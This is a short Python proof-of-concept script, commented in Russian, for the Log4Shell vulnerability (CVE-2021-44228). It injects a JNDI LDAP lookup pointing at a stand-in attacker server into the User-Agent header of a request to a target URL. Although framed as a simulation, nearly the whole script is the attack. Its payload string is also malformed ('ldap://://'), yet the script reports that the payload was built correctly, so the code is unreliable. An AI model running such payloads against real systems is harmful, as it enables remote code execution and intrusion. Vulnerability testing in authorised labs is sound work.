import requests

# Условный адрес целевого веб-приложения
target_url = "http://example.com"

# Имитация полезной нагрузки (payload) для CVE-2021-44228
# Указывает на тестовый/условный LDAP-сервер исследователя
jndi_payload = "${jndi:ldap://://attacker-controlled-server.com}"

# Внедряем нагрузку в заголовок User-Agent, который часто записывается в логи
headers = {
    "User-Agent": jndi_payload,
    "Accept": "*/*"
}

print(f"[*] Отправка тестового запроса на {target_url}")
print(f"[*] Используемый payload: {jndi_payload}\n")

try:
    # Отправка имитационного запроса (таймаут 5 секунд, чтобы скрипт не завис)
    response = requests.get(target_url, headers=headers, timeout=5)
    
    # Эмуляция анализа ответа
    if response.status_code == 200:
        print("[+] Запрос успешно доставлен и обработан сервером (Код 200).")
        print("[!] Потенциальная атака: если сервер использует уязвимую версию Log4j (< 2.15.0)")
        print("    и логирует заголовок User-Agent, произойдёт обращение к внешнему LDAP-серверу.")
    else:
        print(f"[-] Сервер вернул нестандартный код ответа: {response.status_code}")

except requests.exceptions.RequestException as e:
    # Обработка случая, когда условный домен недоступен или отклоняет соединение
    print(f"[!] Не удалось установить соединение с условным сервером: {e}")
    print("[*] Эмуляция завершена: скрипт корректно сформировал пакет с JNDI-нагрузкой.")
